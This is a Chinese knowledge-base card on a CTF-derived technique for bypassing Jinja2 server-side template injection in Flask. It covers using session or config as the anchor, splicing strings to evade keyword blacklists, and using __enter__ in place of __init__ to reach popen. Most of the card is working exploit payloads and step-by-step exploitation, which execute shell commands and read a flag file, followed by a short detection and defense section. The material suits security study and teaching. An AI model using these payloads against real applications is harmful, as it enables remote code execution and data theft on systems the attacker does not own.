---
id: web-python-ssti-jinja2-session-config-enter-anchor-bypass
title: Jinja2 SSTI 黑名单下的替代逃逸锚点：request/class 被禁时用 session/config 字典键访问，__init__ 被禁时用 __enter__ 取 __globals__
type: scenario
domain: web
path: web/python/ssti
technique: jinja2-ssti-alternate-anchor-session-config-enter
tags:
- python
- flask
- jinja2
- ssti
- bypass
- session
- config
- enter
- popen
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V909
  verified_at: '2026-11-17T15:52:29+08:00'
  notes: 已对照 9083 原文（重点 1149-1315 行）与关键图复核：img23 {{session['__cla'+'ss__']}} 回显 <class 'flask.sessions.NullSession'>（flask真香 21003）；img25 子类枚举页搜索 os._wrap_close 命中；img30/33 Flask PLUS 21004 的 __enter__ payload（...['__subcla'+'sses__'][256].__enter__.__globals__['po'+'pen']('ls /').read）回显根目录列表含 Th1s_is__F1114g，与原文/卡内 PoC 逐字一致；__bases__ x4 到 object、[312] os._wrap_close（真香）、[256]（PLUS）与原文一致。修正：原文黑名单第一段含 config（卡内一句结论/触发条件遗漏），已补并区分「session 未过滤、config 未过滤时亦可用」；session 实际类型补 NullSession。dedup：与 flask-globals-rce（lipsum/config 常规链）、dict-join、hex-attr 等卡为关联，session 锚点与 __enter__ 替代未在既有卡中出现，非同一链；dup-scan 无 pair。未读图：按 120 图上限仅补读 23/25/30/33/34，其余（img01/09/10/11/18/20/21/22/24/27/29/31/32/35/36 及未补读的 12-17、19、26、28、37、38 等）沿用提取员已读记录，未独立复核。原文无版本区间，affected_versions 未设。未复现。
url: /docs/web/python/ssti/web-python-ssti-jinja2-session-config-enter-anchor-bypass/
draft: false
kb_aliases:
- SSTI session 逃逸
- session['__cla'+'ss__']
- config 对象逃逸
- __enter__ 代替 __init__
- Flask PLUS SSTI
---

## 一句话结论

当 Jinja2 SSTI 的 WAF 把 `request`、`class`、`mro`、`args`、`open`、`eval`、`builtins`、`import`（题中还有 `config`）等关键字直接正则删除时，可以改用 Flask 模板中未被过滤的 `session`（`config` 未被过滤时也可用）对象作为逃逸锚点：`session` 是 dict，用字符串拼接的键 `session['__cla'+'ss__']` 即可取到类，再 `__bases__` 走到 object、`__subcla'+'sses__` 枚举子类；当 `__init__`、`os`、`__builtins__`、`__import__` 等进一步被禁时，用 `__enter__` 替代 `__init__` 同样能访问 `__globals__`，再用 `'po'+'pen'` 拼接出 `popen` 执行命令。

## 原理

- **被禁的常用锚点**：常规 payload 依赖 `request`（传参）、`().__class__`（起点）、`__init__`（取函数 globals）。当这些字面量被正则删除且无法嵌套绕过时，需要寻找模板上下文中**同样能到达 object/函数作用域**的替代对象。
- **session 作为锚点**：Flask 模板默认注入 `session` 对象，本质是 `SecureCookieSession`/`NullSession` 等 dict 子类（原文截图中为 `flask.sessions.NullSession`），未被过滤时可直接 `session['__class__']` 取类；由于键是字符串，可写成 `session['__cla'+'ss__']`，绕过对 `class` 子串的匹配。随后沿 `__bases__` 逐级到 `object`（Python 3 中 str 的继承链更深，需多级 `__bases__[0]`），再 `['__subcla'+'sses__']()` 枚举子类，定位 `os._wrap_close` 后经 `__init__.__globals__['po'+'pen']('cmd').read()` 执行命令。
- **config 作为锚点**：若 `session` 被过滤而 `config` 未过滤，同理可用 `config` 对象（Flask Config，dict 子类）的键访问作为替代入口。
- **__enter__ 替代 __init__**：`__init__` 被禁时，类实例的 `__enter__`（上下文管理器协议）与 `__init__` 一样是定义在类上的方法，通过 `instance.__enter__.__globals__` 同样能拿到该方法所属模块的全局命名空间（含 `popen`/`os`）；原文实测在该场景 payload 可用。
- **目的不变**：所有替代手段最终都是到达 `__globals__`（模块全局，含 os/popen）或 `__builtins__`（eval/import），再用字符串拼接 / 相邻字面量 / 过滤器等方式拼出被禁关键字。
- **影响**：会话对象与配置对象由框架默认注入，只要模板渲染可控且黑名单不完整，替代锚点几乎总能找到，属于“黑名单无法穷举对象图”的典型。

## 触发条件

- 存在 Jinja2 SSTI（用户输入进入 `render_template_string`/模板）；
- WAF/黑名单过滤 `request`、`class`、`mro`、`args`、`open`、`eval`、`builtins`、`import`（flask 真香中还有 `config`）等常用词，但未过滤 `session`（或 `config` 未被过滤时可用 config）或未限制字符串拼接；
- 进一步场景中 `__init__`、`os`、`__builtins__`、`__import__`、`getattr`、`__dict__`、`file` 被过滤，但 `__enter__` 与 `__globals__` 可用；
- 目标为 Flask（模板上下文注入 session/config），Python 3 环境（子类索引与继承链需按实际环境枚举）。

## 利用步骤

1. 探测过滤：提交 `{{7*7}}` 确认 SSTI，再分别测试 `request`、`class`、`session`、`config`、`__init__`、`__enter__`、`__globals__` 等字面量是否被删/被拒。
2. 找锚点：若 `request`/`class` 被禁，尝试 `{{session['__cla'+'ss__']}}` 与 `{{config}}`；确认能取到类对象。
3. 走到 object：按 Python 3 继承链逐级 `__bases__[0]`（str → object 需多级），或直接用 `session['__cla'+'ss__']['__ba'+'ses__'][0]` 等拼接形式。
4. 枚举子类并定位：`['__subcla'+'sses__']()` 后爆破/按类名找 `os._wrap_close`（原文索引 312）或 `subprocess.Popen`，查看 `__globals__` 中的 `popen`。
5. 若 `__init__` 被禁：改用 `.__enter__.__globals__`；若 `os`/`popen` 被禁：用 `'po'+'pen'`、`'o'+'s'` 等字符串拼接或经 `session`/`config` 取值。
6. 执行 `popen('ls /').read()` 验证，再读取 flag/反弹 shell。

## PoC

```jinja2
{{session['__cla'+'ss__']}}
{{session['__cla'+'ss__'].__bases__[0].__bases__[0].__bases__[0].__bases__[0]}}
{{session['__cla'+'ss__'].__bases__[0].__bases__[0].__bases__[0].__bases__[0]['__subcla'+'sses__']()}}
```

```jinja2
{{session['__cla'+'ss__'].__bases__[0].__bases__[0].__bases__[0].__bases__[0]['__subcla'+'sses__']()[312].__init__.__globals__['po'+'pen']('ls /').read()}}
```

`__init__` 被禁时用 `__enter__`：

```jinja2
{{session['__cla'+'ss__'].__bases__[0].__bases__[0].__bases__[0].__bases__[0]['__subcla'+'sses__']()[256].__enter__.__globals__['po'+'pen']('cat /Th1s_is__F1114g').read()}}
```

## 变体与关联

- 变体：锚点换 `config`、`lipsum`、`url_for`、`get_flashed_messages` 等模板全局对象；键访问换 `|attr()`、`__getitem__`、相邻字符串字面量。
- 变体：`__enter__` 之外还可用 `__exit__`、`__del__`、类方法/静态方法等一切定义在类上的函数取 `__globals__`。
- 关联：[[web-python-ssti-jinja2-flask-globals-rce]]——模板全局对象（lipsum/config）直接取 globals 的常规入门链。
- 关联：[[web-python-ssti-jinja2-waf-bypass-hex-attr-args]]——`\x5f`/`|attr`/`request` 取参的编码与属性绕法，可与本卡叠加。
- 关联：[[web-python-ssti-jinja2-dict-join-keyword-construction]]、[[web-python-ssti-jinja2-print-tag-adjacent-literal-json-cmd]]——关键字拼接与相邻字面量构造。
- 边界：target 非 Flask（无 session/config 全局）时需换引擎对象的替代锚点；完全白名单渲染/禁用模板表达式时失效。

## 检测与防御

- 检测：请求参数中出现 `session['__cla`、`['__subcla`、`__enter__`、`'po'+'pen'`、`__globals__` 等拼接特征；模板报错信息中出现对象/类名；页面异常后进程派生 shell/curl。
- 防御：不要用字符串黑名单防 SSTI；用户输入一律不作为模板渲染（`render_template_string` 改参数化模板/`render_template`）；启用 Jinja2 SandboxedEnvironment 并正确配置 `is_safe_attribute`；对模板渲染做白名单变量与上下文最小化（不注入 session/config）。
